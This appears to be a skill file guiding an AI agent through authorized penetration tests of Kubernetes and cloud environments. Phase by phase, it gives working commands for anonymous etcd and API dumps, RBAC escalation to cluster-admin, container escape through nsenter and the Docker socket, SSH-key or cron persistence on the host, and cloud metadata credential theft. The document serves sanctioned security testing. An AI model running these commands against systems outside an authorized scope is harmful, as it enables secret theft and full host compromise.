---
name: cloud-k8s
description: "Invoke skill when the engagement authorizes testing cloud and Kubernetes surfaces: exposed control planes and kubelets, anonymous API access, RBAC over-permission, service-account token abuse, etcd, container escape paths, cloud storage buckets, IAM misconfiguration, and metadata credential chains."
---

# Cloud and Kubernetes Testing

Companion to `api-security` and `ssrf`. Standing finding quality gates apply — a cloud finding is only real once you show the concrete reachable resource, not just "port 6443 is open".

## Boundaries

- Read-only by default. `kubectl get`/`describe` freely; `create`/`delete` only against namespaces you were told are disposable.
- Bucket enumeration is cheap; keep it to the target's name patterns rather than a global wordlist.
- Metadata credential use: read the policy, do not assume the role's full permissions.

## Phase 1: exposed control plane

`TARGET` below is a placeholder — substitute the in-scope host you are testing.

```bash
# anonymous API server
curl -sk https://TARGET:6443/version
curl -sk https://TARGET:6443/api/v1/namespaces
curl -sk https://TARGET:6443/api/v1/pods
```

- Anonymous `system:anonymous` access to `/api` or `/apis` is a finding. Enumerate what it can read.
- `/api/v1/secrets` readable anonymously is critical.
- Kubelet: `curl -sk https://TARGET:10250/pods`, `/metrics`, `/healthz`. `10255` is the old read-only port.
- etcd: `2379`/`2380`. `etcdctl --endpoints=... get / --prefix --keys-only` with no auth dumps every secret. **etcdctl is not in the image** — the same dump over HTTP: `curl -s "http://TARGET:2379/v3/kv/range" -X POST -d '{"key":"Lw==","range_end":"AA==","keys_only":true}'` (base64 `/` and `\0`), then `v3/kv/range` per key.
- Dashboard: `8443`/`30000+`. Check for skip-login and default tokens.

## Phase 2: RBAC and service accounts

- With any token: `kubectl auth can-i --list` shows the full permission set. `*` on `*` is cluster-admin.
- `create pods` alone is enough for cluster-admin: mount the default SA, or a privileged pod with a hostPath.
- `get secrets` in any namespace → read every SA token → escalate.
- `create rolebindings` → bind yourself to cluster-admin.
- `escalate`/`bind` verbs on roles are direct escalation.
- Check for SA tokens mounted into pods you can exec into, and for long-lived tokens in `kube-system`.

## Phase 3: container escape

- `privileged: true` → mount the host: `nsenter -t 1 -m -u -i -n -p -- sh`.
- `hostPath: /` → read the host filesystem, drop a key in `/root/.ssh`, or write a cron.
- `hostPID`/`hostNetwork` → `nsenter` into PID 1, or sniff host traffic.
- `CAP_SYS_ADMIN` → `mount` the host device.
- Docker socket mounted (`/var/run/docker.sock`) → `docker run -v /:/host --privileged` and read everything. **docker CLI is not in the image** — drive the socket with `curl --unix-socket /var/run/docker.sock`: `POST /v1.41/containers/create` with the bind+privileged HostConfig, then `POST /containers/ID/start` and `POST /containers/ID/exec`.
- Check `/proc/1/cgroup` and `/.dockerenv` to confirm you are in a container before claiming escape.

## Phase 4: cloud storage and IAM

- Buckets: `https://BUCKET.s3.amazonaws.com/`, `https://storage.googleapis.com/BUCKET`, `https://BUCKET.blob.core.windows.net/`. Try `?list-type=2` for listing.
- Name patterns: `target`, `target-backup`, `target-dev`, `target-prod`, `target-assets`, `target-logs`.
- Public write is a separate, higher finding than public read — test with a small object.
- IAM: from a metadata credential, `aws sts get-caller-identity`, then `aws iam list-attached-role-policies` and `list-role-policies`. Over-permission (`*:*`) is the finding. The `aws` CLI is not in the image — `pip3 install --break-system-packages awscli`, or hit the same APIs with a SigV4 `curl`.
- Check for long-lived keys in bucket objects, CI configs, and `.env` files.

## Phase 5: metadata credential chain

- From SSRF or a pod: `http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE` returns temporary keys.
- Export them and run `aws sts get-caller-identity` to confirm, then enumerate (same CLI caveat as above).
- GCP: `metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token` with `Metadata-Flavor: Google`.
- Azure: managed identity endpoint `169.254.169.254/metadata/identity/oauth2/token?resource=...` with `Metadata: true`.

## Tools

| Tool | Use | Notes |
|---|---|---|
| kubectl | all cluster work | in image; needs a token or kubeconfig |
| curl | API, kubelet, metadata, buckets, etcd, docker socket | always available |
| etcdctl | etcd dump | **not in image**; curl recipe above |
| aws / gcloud / az CLI | IAM enumeration | **not in image**; `pip3 install --break-system-packages awscli` or use the raw signed HTTP call |
| kube-hunter | automated cluster sweep | **not in image**: `pip3 install --break-system-packages kube-hunter` |

## Completion self-check

- [ ] anonymous access confirmed with the actual response body.
- [ ] RBAC permission set listed, not assumed.
- [ ] escape confirmed by reading a host file, not just by seeing `privileged: true`.
- [ ] bucket read/write proven with a real object.
- [ ] credential chain ends at a confirmed identity.

---
## Worker checklist (every run)

- Restate the intent in one line and do only that; no opportunistic detours.
- One request per hypothesis; write raw output into the task directory before summarising it.
- Record each candidate as a fact with its evidence: endpoint, response body, permission list, captured file.
- Stop on the first environmental failure (missing tool, blocked egress, TLS/proxy) and hand off with one copy-pastable command.
- Respect pacing: 2 req/s per host, one request in flight, unless the scan format needs more.
- Before finishing: list what was tested, what was skipped, and why.
- Never claim a result you did not observe; quote the raw line.

## Penetration testing checklist

- Anonymous API server, kubelet, etcd, dashboard access.
- RBAC permission set via `auth can-i --list`; escalation verbs.
- SA token harvesting and reuse.
- Escape paths: privileged, hostPath, hostPID, SYS_ADMIN, docker socket.
- Bucket listing and public write.
- IAM over-permission from any credential.
- Metadata credential chain to a confirmed identity.
- Prove impact end to end; a suspected pattern is not a finding until the request and response show the outcome.
- Record negative results too: "not vulnerable" with the tested payload is coverage.
